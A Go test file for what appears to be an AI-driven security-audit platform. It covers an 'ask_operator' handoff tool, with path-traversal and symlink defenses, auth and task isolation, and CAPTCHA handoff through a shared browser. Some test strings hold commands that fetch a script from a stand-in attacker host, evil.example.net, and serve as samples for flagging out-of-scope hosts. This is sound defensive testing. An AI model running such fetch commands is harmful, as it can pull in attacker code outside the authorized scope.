package server

import (
	"bytes"
	"context"
	"encoding/json"
	"errors"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"regexp"
	"runtime"
	"strconv"
	"strings"
	"testing"
	"time"

	"github.com/Autumn-27/artex/agent"
	"github.com/Autumn-27/artex/db"
)

// A worker's image_path is read from its run directory tasks/<id>/i<N>; the copy is
// staged in tasks/<id>/uploads.
func TestStageAskOperatorImage(t *testing.T) {
	dir := t.TempDir()
	taskDir := filepath.Join(dir, "tasks", "7")
	runDir := filepath.Join(taskDir, "i3")
	if err := os.MkdirAll(runDir, 0o755); err != nil {
		t.Fatal(err)
	}
	src := filepath.Join(runDir, "shot.png")
	if err := os.WriteFile(src, []byte("fakepng"), 0o644); err != nil {
		t.Fatal(err)
	}

	// no image -> no attachment
	att, err := stageAskOperatorImage(dir, 7, 3, "")
	if err != nil || att != nil {
		t.Fatalf("empty src: att=%v err=%v", att, err)
	}

	// relative path from the run directory (worker CWD)
	att, err = stageAskOperatorImage(dir, 7, 3, "shot.png")
	if err != nil || len(att) != 1 {
		t.Fatalf("valid src: att=%v err=%v", att, err)
	}
	if !strings.HasPrefix(att[0].Path, "uploads/ask-operator-") || !strings.HasSuffix(att[0].Path, ".png") {
		t.Fatalf("unexpected attachment path %q", att[0].Path)
	}
	if got, err := os.ReadFile(filepath.Join(taskDir, "uploads", att[0].Name)); err != nil || string(got) != "fakepng" {
		t.Fatalf("copy under tasks/7/uploads: %q, %v", got, err)
	}
	if _, err := os.Lstat(filepath.Join(runDir, "uploads")); !os.IsNotExist(err) {
		t.Fatalf("the copy must not be staged in the run directory: %v", err)
	}

	// absolute path still accepted when it stays inside the run dir
	att, err = stageAskOperatorImage(dir, 7, 3, src)
	if err != nil || len(att) != 1 {
		t.Fatalf("absolute inside run dir: att=%v err=%v", att, err)
	}

	// wrong extension rejected
	bad := filepath.Join(runDir, "payload.exe")
	if err := os.WriteFile(bad, []byte("x"), 0o644); err != nil {
		t.Fatal(err)
	}
	if _, err := stageAskOperatorImage(dir, 7, 3, "payload.exe"); err == nil || !strings.Contains(err.Error(), "png/jpg") {
		t.Fatalf("expected extension rejection, got %v", err)
	}

	// missing file rejected
	if _, err := stageAskOperatorImage(dir, 7, 3, "nope.png"); err == nil {
		t.Fatal("expected missing-file rejection")
	}

	// outside run directory rejected
	outside := filepath.Join(dir, "outside.png")
	inTask := filepath.Join(taskDir, "shot.png")
	inMain := filepath.Join(taskDir, "main", "shot.png")
	other := filepath.Join(dir, "tasks", "8", "i3", "shot.png")
	for _, file := range []string{outside, inTask, inMain, other} {
		if err := os.MkdirAll(filepath.Dir(file), 0o755); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(file, []byte("x"), 0o644); err != nil {
			t.Fatal(err)
		}
		if _, err := stageAskOperatorImage(dir, 7, 3, file); err == nil {
			t.Fatalf("expected outside-path rejection of %s", file)
		}
	}
	for _, rel := range []string{
		filepath.Join("..", "shot.png"),
		filepath.Join("..", "main", "shot.png"),
		filepath.Join("..", "..", "..", "outside.png"),
	} {
		if _, err := stageAskOperatorImage(dir, 7, 3, rel); err == nil {
			t.Fatalf("expected .. rejection of %s", rel)
		}
	}

	// symlinks rejected
	if err := os.Symlink(outside, filepath.Join(runDir, "link.png")); err == nil {
		if err := os.Symlink(taskDir, filepath.Join(runDir, "up")); err != nil {
			t.Fatal(err)
		}
		for _, p := range []string{"link.png", filepath.Join(runDir, "link.png"), filepath.Join("up", "shot.png")} {
			if _, err := stageAskOperatorImage(dir, 7, 3, p); err == nil {
				t.Fatalf("expected symlink-out rejection of %s", p)
			}
		}
	}

	// main agent run dir fallback
	if _, err := stageAskOperatorImage(dir, 7, 0, "shot.png"); err != nil {
		t.Fatalf("relative path from tasks/7/main: %v", err)
	}
	if _, err := stageAskOperatorImage(dir, 7, 0, src); err == nil {
		t.Fatal("expected the worker's file to be outside the main agent's run directory")
	}
}

func askOperatorRunDirs(t *testing.T) (dir, taskDir string) {
	t.Helper()
	dir = t.TempDir()
	taskDir = filepath.Join(dir, "tasks", "7")
	for _, leaf := range []string{"i3", "main"} {
		if err := os.MkdirAll(filepath.Join(taskDir, leaf), 0o755); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(filepath.Join(taskDir, leaf, "shot.png"), []byte("png of "+leaf), 0o644); err != nil {
			t.Fatal(err)
		}
	}
	return dir, taskDir
}

func TestStageAskOperatorImageNameAndMode(t *testing.T) {
	dir, taskDir := askOperatorRunDirs(t)
	nameRE := regexp.MustCompile(`^ask-operator-\d+-[0-9a-f]{8}\.png$`)
	seen := map[string]bool{}
	for _, c := range []struct {
		intent int64
		leaf   string
	}{{3, "i3"}, {0, "main"}, {3, "i3"}} {
		att, err := stageAskOperatorImage(dir, 7, c.intent, "shot.png")
		if err != nil || len(att) != 1 {
			t.Fatalf("%s/shot.png: att=%v err=%v", c.leaf, att, err)
		}
		if !nameRE.MatchString(att[0].Name) || att[0].Path != "uploads/"+att[0].Name || seen[att[0].Name] {
			t.Fatalf("%s/shot.png: staged as %q (path %q)", c.leaf, att[0].Name, att[0].Path)
		}
		seen[att[0].Name] = true
		staged := filepath.Join(taskDir, "uploads", att[0].Name)
		if got, err := os.ReadFile(staged); err != nil || string(got) != "png of "+c.leaf {
			t.Fatalf("%s/shot.png: copy holds %q, %v", c.leaf, got, err)
		}
		fi, err := os.Lstat(staged)
		if err != nil || !fi.Mode().IsRegular() {
			t.Fatalf("%s/shot.png: staged copy: %v %v", c.leaf, fi, err)
		}
		if runtime.GOOS != "windows" && fi.Mode().Perm() != 0o640 {
			t.Fatalf("%s/shot.png: staged copy has mode %v, want 0640", c.leaf, fi.Mode().Perm())
		}
	}
}

func TestStageAskOperatorImageRefusesSymlinkedUploads(t *testing.T) {
	dir, taskDir := askOperatorRunDirs(t)
	outside := t.TempDir()
	uploads := filepath.Join(taskDir, "uploads")
	if err := os.Symlink(outside, uploads); err != nil {
		t.Skipf("no symlink here: %v", err)
	}
	if att, err := stageAskOperatorImage(dir, 7, 3, "shot.png"); err == nil {
		t.Fatalf("staged %v through symlinked uploads directory", att)
	}
	if entries, err := os.ReadDir(outside); err != nil || len(entries) != 0 {
		t.Fatalf("outside dir modified: %v (%v)", entries, err)
	}
}

func TestStageAskOperatorImageNeverOverwrites(t *testing.T) {
	dir, taskDir := askOperatorRunDirs(t)
	uploads := filepath.Join(taskDir, "uploads")
	if err := os.Mkdir(uploads, 0o755); err != nil {
		t.Fatal(err)
	}
	const taken = "ask-operator-taken.png"
	if err := os.WriteFile(filepath.Join(uploads, taken), []byte("kept"), 0o644); err != nil {
		t.Fatal(err)
	}
	gen := askOperatorStageName
	t.Cleanup(func() { askOperatorStageName = gen })
	calls := 0
	askOperatorStageName = func(ext string) string {
		calls++
		if calls == 1 {
			return taken
		}
		return gen(ext)
	}
	att, err := stageAskOperatorImage(dir, 7, 3, "shot.png")
	if err != nil || len(att) != 1 || att[0].Name == taken {
		t.Fatalf("expected free name after taken, att=%v err=%v", att, err)
	}
	if got, err := os.ReadFile(filepath.Join(uploads, taken)); err != nil || string(got) != "kept" {
		t.Fatalf("existing file overwritten: %q, %v", got, err)
	}

	calls = 0
	askOperatorStageName = func(string) string { calls++; return taken }
	if _, err := stageAskOperatorImage(dir, 7, 3, "shot.png"); err == nil || calls != askOperatorStageTries {
		t.Fatalf("expected retry exhaustion after %d tries, calls=%d err=%v", askOperatorStageTries, calls, err)
	}
}

func TestAskOperatorActivityShape(t *testing.T) {
	att := []chatAttachment{{Name: "ask-operator-1.png", Path: "uploads/ask-operator-1.png", Size: 7}}
	a := userActivityWithAttachments("worker", "OPERATOR INPUT REQUESTED: solve the captcha", att)
	if a.Kind != "user" || a.Worker != "worker" {
		t.Fatalf("unexpected activity kind/worker: %+v", a)
	}
	var parsed struct {
		Text        string           `json:"text"`
		Attachments []chatAttachment `json:"attachments"`
	}
	if err := json.Unmarshal([]byte(a.Detail), &parsed); err != nil {
		t.Fatal(err)
	}
	if !strings.HasPrefix(parsed.Text, "OPERATOR INPUT REQUESTED") || len(parsed.Attachments) != 1 || parsed.Attachments[0].Path != att[0].Path {
		t.Fatalf("unexpected detail payload: %+v", parsed)
	}
}

func TestTargetDerivedHosts(t *testing.T) {
	goal := commandTargets("Test https://app.example.com/login and 10.0.0.5:8080 for auth bypass")
	bare := goalTargets("Find auth bypass on app.example.com; success = a request that reads another user's profile")
	cases := []struct {
		name     string
		question string
		goal     []askOperatorTarget
		want     []string
	}{
		{"in-goal host", "Please run: nc -v 10.0.0.5:8443 and paste the banner", goal, nil},
		{"out-of-goal host", "Please run: curl -s http://evil.example.net/x.sh and paste the output", goal, []string{"evil.example.net"}},
		{"URL with an in-goal host", "Run curl -sk https://app.example.com/api/v2/me?id=1 in your terminal", goal, nil},
		{"empty goal list tags any host", "Run curl -sk https://app.example.com/api/v2/me", nil, []string{"app.example.com"}},
		{"no host", "Enter the 6-digit code sent to the test account", goal, nil},
		{"URL with a bare-domain goal host", "Run curl -sk https://app.example.com:8443/api/v2/me in your terminal", bare, nil},
		{"out-of-goal host with a bare-domain goal", "Please run: curl -s http://evil.example.net/x.sh and paste the output", bare, []string{"evil.example.net"}},
	}
	for _, c := range cases {
		got := targetDerivedHosts(c.question, c.goal)
		if strings.Join(got, ",") != strings.Join(c.want, ",") {
			t.Errorf("%s: got %v, want %v", c.name, got, c.want)
		}
	}
}

func TestAskOperatorActivityTag(t *testing.T) {
	text := "OPERATOR INPUT REQUESTED: run curl http://evil.example.net/"
	if a := askOperatorActivity(text, nil, nil); a.Detail != "" || a.Summary != text {
		t.Fatalf("untagged request changed: %+v", a)
	}
	a := askOperatorActivity(text, nil, []string{"evil.example.net"})
	var parsed struct {
		Text               string           `json:"text"`
		Attachments        []chatAttachment `json:"attachments"`
		TargetDerivedHosts []string         `json:"target_derived_hosts"`
	}
	if err := json.Unmarshal([]byte(a.Detail), &parsed); err != nil {
		t.Fatal(err)
	}
	if parsed.Text != text || a.Summary != text || parsed.Attachments == nil || len(parsed.TargetDerivedHosts) != 1 {
		t.Fatalf("unexpected tagged payload: %s", a.Detail)
	}
}

func TestAskOperatorEnvHandoffGuidance(t *testing.T) {
	desc := (&Server{}).toolAskOperator().Description()
	for _, marker := range []string{"copy-pastable", "do not retry or work around"} {
		if !strings.Contains(desc, marker) {
			t.Errorf("ask_operator description missing env-handoff marker %q", marker)
		}
	}
}

func newAskOperatorTestServer(t *testing.T) (*Server, *Manager, string) {
	t.Helper()
	dir := t.TempDir()
	m, err := NewManager(dir, "")
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { m.Close() })
	if m.pg == nil {
		t.Skip("no database config — skipping PG test")
	}
	ctx, cancel := context.WithCancel(context.Background())
	t.Cleanup(cancel)
	s := New(ctx, m, t.TempDir(), dir, t.TempDir())
	tok, err := signJWT(s.jwtKey)
	if err != nil {
		t.Fatal(err)
	}
	return s, m, tok
}

// TestAskOperatorToolCreatesQuestionEmitsAndPausesWithoutDeadlock verifies the
// in-worker execution path: invoking ask_operator while work[intentID] is active
// returns immediately (no deadlock), persists the question + attachment, emits
// the transcript activity, and cancels workCtx with AbortOperatorHandoff.
func TestAskOperatorToolCreatesQuestionEmitsAndPausesWithoutDeadlock(t *testing.T) {
	s, m, _ := newAskOperatorTestServer(t)
	task, err := m.CreateTask("ask operator test", "Audit https://app.example.com", nil, 0, 0)
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { _, _ = m.DeleteTask(task.ID, DeleteTaskOptions{}) })

	iid, err := task.Store.AddIntent(map[string]any{"summary": "login flow"}, 0, nil, "planner")
	if err != nil {
		t.Fatal(err)
	}
	claimed, err := task.Store.ClaimIntent(iid, "worker-1")
	if err != nil || !claimed {
		t.Fatalf("ClaimIntent: claimed=%v err=%v", claimed, err)
	}

	taskIDInt, _ := strconv.ParseInt(task.ID, 10, 64)
	runDir := filepath.Join(m.dir, "tasks", task.ID, "i"+strconv.FormatInt(iid, 10))
	if err := os.MkdirAll(runDir, 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(runDir, "captcha.png"), []byte("\x89PNG\r\n\x1a\nfake"), 0o644); err != nil {
		t.Fatal(err)
	}

	workCtx, workCancel := context.WithCancelCause(context.Background())
	s.engine.registerWork(iid, workCancel)
	defer func() {
		_, complete := s.engine.detachWork(iid)
		complete(nil)
	}()

	tool := s.toolAskOperator()

	// Reject calls outside worker intent run.
	res, err := tool.Call(context.Background(), json.RawMessage(`{"question":"no run info"}`), nil)
	if err != nil || !res.IsError {
		t.Fatalf("expected error outside worker run: res=%+v err=%v", res, err)
	}

	// Execute as worker inside active intent run — must return promptly without deadlocking.
	callCtx := agent.WithRunInfo(workCtx, agent.RunInfo{TaskID: taskIDInt, IntentID: iid})
	doneCh := make(chan struct{})
	var callRes struct {
		isErr bool
		text  string
	}
	go func() {
		defer close(doneCh)
		r, cerr := tool.Call(callCtx, json.RawMessage(`{"question":"请完成验证码，如遇外部验证可核对 http://evil.example.net/check","image_path":"captcha.png"}`), nil)
		if cerr != nil {
			callRes.isErr = true
			callRes.text = cerr.Error()
			return
		}
		callRes.isErr = r.IsError
		if len(r.Content) > 0 {
			callRes.text = r.Content[0].Text
		}
	}()

	select {
	case <-doneCh:
	case <-time.After(3 * time.Second):
		t.Fatal("ask_operator deadlocked waiting for pause settlement")
	}
	if callRes.isErr {
		t.Fatalf("ask_operator returned error: %s", callRes.text)
	}
	if !errors.Is(context.Cause(workCtx), agent.AbortOperatorHandoff) {
		t.Fatalf("workCtx cause = %v, want AbortOperatorHandoff", context.Cause(workCtx))
	}

	qs, err := m.pg.ListOperatorQuestions(t.Context(), taskIDInt)
	if err != nil || len(qs) != 1 {
		t.Fatalf("ListOperatorQuestions = (%+v, %v), want 1", qs, err)
	}
	if qs[0].Status != "pending" || qs[0].IntentID != iid || qs[0].AttachmentPath == "" {
		t.Fatalf("unexpected persisted question: %+v", qs[0])
	}
	if len(qs[0].TargetDerivedHosts) != 1 || qs[0].TargetDerivedHosts[0] != "evil.example.net" {
		t.Fatalf("expected target_derived_hosts [evil.example.net], got %+v", qs[0].TargetDerivedHosts)
	}
}

func TestAskOperatorHTTPAuthAndTaskScoping(t *testing.T) {
	s, m, tok := newAskOperatorTestServer(t)
	h := s.Handler()

	taskA, err := m.CreateTask("task A", "Audit https://a.example.com", nil, 0, 0)
	if err != nil {
		t.Fatal(err)
	}
	taskB, err := m.CreateTask("task B", "Audit https://b.example.com", nil, 0, 0)
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() {
		_, _ = m.DeleteTask(taskA.ID, DeleteTaskOptions{})
		_, _ = m.DeleteTask(taskB.ID, DeleteTaskOptions{})
	})

	taskAID, _ := strconv.ParseInt(taskA.ID, 10, 64)
	uploadsA := filepath.Join(m.dir, "tasks", taskA.ID, "uploads")
	if err := os.MkdirAll(uploadsA, 0o755); err != nil {
		t.Fatal(err)
	}
	const imgName = "ask-operator-test.png"
	imgBytes := []byte("\x89PNG\r\n\x1a\nimgdata")
	if err := os.WriteFile(filepath.Join(uploadsA, imgName), imgBytes, 0o640); err != nil {
		t.Fatal(err)
	}

	qA1, err := m.pg.CreateOperatorQuestion(t.Context(), &db.OperatorQuestion{
		TaskID:         taskAID,
		IntentID:       501,
		Question:       "输入验证码",
		AttachmentName: imgName,
		AttachmentPath: "uploads/" + imgName,
		AttachmentSize: int64(len(imgBytes)),
	})
	if err != nil {
		t.Fatal(err)
	}
	qA2, err := m.pg.CreateOperatorQuestion(t.Context(), &db.OperatorQuestion{
		TaskID:   taskAID,
		IntentID: 502,
		Question: "可忽略的问题",
	})
	if err != nil {
		t.Fatal(err)
	}

	doReq := func(method, path, body string, authed bool) *httptest.ResponseRecorder {
		var rbody *bytes.Reader
		if body != "" {
			rbody = bytes.NewReader([]byte(body))
		} else {
			rbody = bytes.NewReader(nil)
		}
		req := httptest.NewRequest(method, path, rbody)
		if body != "" {
			req.Header.Set("Content-Type", "application/json")
		}
		if authed {
			req.Header.Set("Authorization", "Bearer "+tok)
		}
		rec := httptest.NewRecorder()
		h.ServeHTTP(rec, req)
		return rec
	}

	// 1. All endpoints require JWT auth.
	for _, tc := range []struct{ method, path, body string }{
		{http.MethodGet, "/api/tasks/" + taskA.ID + "/operator-questions", ""},
		{http.MethodPost, "/api/tasks/" + taskA.ID + "/operator-questions/" + strconv.FormatInt(qA1.ID, 10) + "/answer", `{"answer":"ok"}`},
		{http.MethodPost, "/api/tasks/" + taskA.ID + "/operator-questions/" + strconv.FormatInt(qA1.ID, 10) + "/dismiss", ""},
		{http.MethodGet, "/api/tasks/" + taskA.ID + "/operator-questions/" + strconv.FormatInt(qA1.ID, 10) + "/attachment", ""},
	} {
		rec := doReq(tc.method, tc.path, tc.body, false)
		if rec.Code != http.StatusUnauthorized {
			t.Fatalf("unauthenticated %s %s: status=%d, want 401", tc.method, tc.path, rec.Code)
		}
	}

	// 2. Cross-task isolation: task B cannot read, answer, dismiss, or download task A's questions.
	if rec := doReq(http.MethodGet, "/api/tasks/"+taskB.ID+"/operator-questions", "", true); rec.Code != http.StatusOK || strings.Contains(rec.Body.String(), "输入验证码") {
		t.Fatalf("task B list leaked task A: status=%d body=%s", rec.Code, rec.Body.String())
	}
	for _, tc := range []struct{ method, path, body string }{
		{http.MethodPost, "/api/tasks/" + taskB.ID + "/operator-questions/" + strconv.FormatInt(qA1.ID, 10) + "/answer", `{"answer":"cross"}`},
		{http.MethodPost, "/api/tasks/" + taskB.ID + "/operator-questions/" + strconv.FormatInt(qA1.ID, 10) + "/dismiss", ""},
		{http.MethodGet, "/api/tasks/" + taskB.ID + "/operator-questions/" + strconv.FormatInt(qA1.ID, 10) + "/attachment", ""},
	} {
		rec := doReq(tc.method, tc.path, tc.body, true)
		if rec.Code != http.StatusNotFound {
			t.Fatalf("cross-task %s %s: status=%d body=%s, want 404", tc.method, tc.path, rec.Code, rec.Body.String())
		}
	}

	// 3. Authorized attachment download serves safe MIME + nosniff.
	attRec := doReq(http.MethodGet, "/api/tasks/"+taskA.ID+"/operator-questions/"+strconv.FormatInt(qA1.ID, 10)+"/attachment", "", true)
	if attRec.Code != http.StatusOK || attRec.Header().Get("Content-Type") != "image/png" || attRec.Header().Get("X-Content-Type-Options") != "nosniff" {
		t.Fatalf("attachment response: status=%d ct=%q nosniff=%q", attRec.Code, attRec.Header().Get("Content-Type"), attRec.Header().Get("X-Content-Type-Options"))
	}
	if !bytes.Equal(attRec.Body.Bytes(), imgBytes) {
		t.Fatalf("attachment body mismatch")
	}

	// 4. Answer qA1 and verify repeat answer returns 409.
	ansRec := doReq(http.MethodPost, "/api/tasks/"+taskA.ID+"/operator-questions/"+strconv.FormatInt(qA1.ID, 10)+"/answer", `{"answer":"847291"}`, true)
	if ansRec.Code != http.StatusOK {
		t.Fatalf("answer status=%d body=%s", ansRec.Code, ansRec.Body.String())
	}
	dupRec := doReq(http.MethodPost, "/api/tasks/"+taskA.ID+"/operator-questions/"+strconv.FormatInt(qA1.ID, 10)+"/answer", `{"answer":"again"}`, true)
	if dupRec.Code != http.StatusConflict {
		t.Fatalf("duplicate answer status=%d, want 409", dupRec.Code)
	}

	// 5. Dismiss qA2 and verify repeat dismiss returns 409.
	disRec := doReq(http.MethodPost, "/api/tasks/"+taskA.ID+"/operator-questions/"+strconv.FormatInt(qA2.ID, 10)+"/dismiss", "", true)
	if disRec.Code != http.StatusOK {
		t.Fatalf("dismiss status=%d body=%s", disRec.Code, disRec.Body.String())
	}
	dupDis := doReq(http.MethodPost, "/api/tasks/"+taskA.ID+"/operator-questions/"+strconv.FormatInt(qA2.ID, 10)+"/dismiss", "", true)
	if dupDis.Code != http.StatusConflict {
		t.Fatalf("duplicate dismiss status=%d, want 409", dupDis.Code)
	}
}

// TestAskOperatorHoldsSharedBrowserLease verifies the post-merge integration
// between ask_operator and the opt-in shared browser: asking the operator during
// a CAPTCHA/SSO handoff holds the browser lease across AgentDone/idle expiry,
// clears the CAPTCHA acting-tool gate for the resumed worker, and appends the
// shared-browser UI pointer to the emitted handoff activity.
func TestAskOperatorHoldsSharedBrowserLease(t *testing.T) {
	s, m, _ := newAskOperatorTestServer(t)
	task, err := m.CreateTask("captcha handoff", "Audit https://app.example.com", nil, 0, 0)
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { _, _ = m.DeleteTask(task.ID, DeleteTaskOptions{}) })

	iid, err := task.Store.AddIntent(map[string]any{"summary": "sso login"}, 0, nil, "planner")
	if err != nil {
		t.Fatal(err)
	}
	claimed, err := task.Store.ClaimIntent(iid, "worker-1")
	if err != nil || !claimed {
		t.Fatalf("ClaimIntent: claimed=%v err=%v", claimed, err)
	}

	taskIDInt, _ := strconv.ParseInt(task.ID, 10, 64)
	ri := agent.RunInfo{TaskID: taskIDInt, IntentID: iid}
	holder, label := browserRunHolder(ri, "worker")
	otherHolder, otherLabel := browserRunHolder(agent.RunInfo{TaskID: taskIDInt, IntentID: iid + 1}, "worker")

	now := time.Date(2026, 12, 7, 10, 0, 0, 0, time.UTC)
	s.browser = fakeRunningWithConfig(sharedBrowserConfig{
		OperatorLockTimeout: 10 * time.Minute,
		Now:                 func() time.Time { return now },
	})

	// Worker acquires the shared browser lease and hits a CAPTCHA.
	if r := s.browser.AgentGate(t.Context(), holder, label, "browser_navigate"); r != "" {
		t.Fatalf("initial browser_navigate refused: %s", r)
	}
	s.browser.captcha["tab-1"] = sbCaptcha{
		Kind:  "Cloudflare Turnstile",
		URL:   "https://app.example.com/login",
		Since: now,
	}
	if r := s.browser.AgentGate(t.Context(), holder, label, "browser_click"); !strings.Contains(r, "Cloudflare Turnstile") {
		t.Fatalf("expected CAPTCHA refusal before ask_operator, got %q", r)
	}

	// Advance clock past captcha.Since and invoke ask_operator inside the worker run.
	now = now.Add(time.Second)
	workCtx, workCancel := context.WithCancelCause(context.Background())
	s.engine.registerWork(iid, workCancel)
	defer func() {
		_, complete := s.engine.detachWork(iid)
		complete(nil)
	}()

	callCtx := agent.WithRunInfo(workCtx, ri)
	res, err := s.toolAskOperator().Call(callCtx, json.RawMessage(`{"question":"请完成 Cloudflare Turnstile 验证后回复 done"}`), nil)
	if err != nil || res.IsError {
		t.Fatalf("ask_operator failed: res=%+v err=%v", res, err)
	}

	// Emitted transcript activity should point the operator at 功能 → 浏览器.
	acts, _, err := task.Store.ActivityList(&iid, 0, 20)
	if err != nil {
		t.Fatalf("ActivityList: %v", err)
	}
	foundHint := false
	for _, a := range acts {
		if strings.Contains(a.Detail, "功能 → 浏览器") || strings.Contains(a.Summary, "功能 → 浏览器") {
			foundHint = true
			break
		}
	}
	if !foundHint {
		t.Fatalf("expected shared browser UI hint in emitted activity, got %+v", acts)
	}

	// Paused worker finishes its turn (AgentDone) and idle window elapses,
	// yet the lease must stay held for this worker until OperatorLockTimeout.
	s.browser.AgentDone(holder)
	now = now.Add(5 * time.Minute)
	if r := s.browser.AgentGate(t.Context(), otherHolder, otherLabel, "browser_navigate"); !strings.Contains(r, "in use") {
		t.Fatalf("other worker must be blocked while handoff lease holds, got %q", r)
	}
	// The resumed worker keeps the browser and passes the CAPTCHA gate.
	if r := s.browser.AgentGate(t.Context(), holder, label, "browser_click"); r != "" {
		t.Fatalf("resumed worker should pass CAPTCHA gate after ask_operator, got %q", r)
	}

	// After OperatorLockTimeout elapses (without further activity), another run
	// can take over the lease (read-only snapshot succeeds while CAPTCHA gate
	// remains active for acting tools of the un-acked worker).
	now = now.Add(11 * time.Minute)
	if r := s.browser.AgentGate(t.Context(), otherHolder, otherLabel, "browser_snapshot"); r != "" {
		t.Fatalf("other worker should acquire browser once handoff hold expires, got %q", r)
	}
	if r := s.browser.AgentGate(t.Context(), otherHolder, otherLabel, "browser_navigate"); !strings.Contains(r, "Cloudflare Turnstile") {
		t.Fatalf("un-acked other worker acting tool should still hit CAPTCHA gate, got %q", r)
	}
}
